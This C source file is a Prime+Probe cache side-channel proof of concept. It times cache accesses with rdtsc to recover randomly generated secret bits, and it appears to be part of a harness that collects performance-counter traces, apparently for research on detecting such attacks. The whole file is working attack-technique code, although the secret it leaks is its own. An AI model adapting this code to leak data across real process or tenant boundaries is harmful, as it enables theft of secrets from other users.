#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sched.h>
#include <stdlib.h>
#include <time.h>
#include "../cacheutils.h"
#include "poc.h"

#define CACHE_SIZE 32768
#define LINE_SIZE 64
#define ASSOC 8
#define NUM_OF_SET 64
uint8_t array[CACHE_SIZE * 2];

size_t hit_histogram[600];
size_t miss_histogram[600];
size_t histogram[2][600];

char message[40] = "This is a Prime+Probe attack.\n";

int main(int argc, char **argv)
{
	struct poc_options options = poc_parse(argc, argv, 32);
	struct poc_result result = poc_results(options.attempts, options.attempts);
	/* Iteration budget from --max-trials; capped so a bare run keeps the
	 * collection shape. 32 attempts leak 4 bytes' worth of bits; the total
	 * iteration count matches the old 4x14000 run, so the per-bit budget
	 * is 1/8 and the trace stays ~2000 PMI samples at period 50,000
	 * (collect_pocs.py passes the target explicitly). */
	unsigned iters = options.max_trials > 1750 ? 1750 : options.max_trials;
	srand(time(0));

	for (unsigned attempt = 0; attempt < options.attempts; attempt++)
	{
		int secret = rand() & 1;
		int seed = rand() % (NUM_OF_SET - 1) + 1;
		memset(array, -1, CACHE_SIZE * 2 * sizeof(uint8_t));
		memset(histogram, 0, sizeof(histogram));
		for (unsigned i = 0; i < iters; i++)
		{
			size_t time, delta;
			// prime
			for (int j = 0; j < ASSOC; j++)
			{
				maccess(array + j * LINE_SIZE * NUM_OF_SET);
				maccess(array + seed * LINE_SIZE + j * LINE_SIZE * NUM_OF_SET);
			}

			for (int k = 0; k < 2; k++)
				for (int j = 0; j < ASSOC; j++)
					maccess(array + seed * LINE_SIZE * secret + j * LINE_SIZE * NUM_OF_SET + CACHE_SIZE);

			// probe
			time = rdtsc();
			maccess(array + seed * LINE_SIZE * (secret));
			delta = rdtsc();
			histogram[secret][MIN(599, delta - time)]++;
			for (volatile int z = 0; z < 100; z++) {}

			time = rdtsc();
			maccess(array + seed * LINE_SIZE * (secret ^ 1));
			delta = rdtsc();
			histogram[secret ^ 1][MIN(599, delta - time)]++;
			for (volatile int z = 0; z < 100; z++) {}
		}
		int cnt[2] = {0, 0}, modes[2] = {0, 0};
		for (int i = 0; i < 2; i++)
		{
			for (int j = 0; j < 600; j++)
			{
				cnt[i] += histogram[i][j];
				if (cnt[i] > iters / 2)
				{
					modes[i] = j;
					break;
				}
			}
		}
		// printf("%d %d\n", modes[0], modes[1]);
		// for (int i = 0; i < 600; i++) {
		//	printf("%3zu: %10zu %10zu\n", i, histogram[0][i], histogram[1][i]);
		// }
		result.values[result.attempted++] = (modes[0] > modes[1]) ? 0 : 1;
		if ((modes[0] > modes[1] && secret == 0) || (modes[1] > modes[0] && secret == 1))
			result.correct++;
	}
	return poc_report("pp", "bit", &result);
}
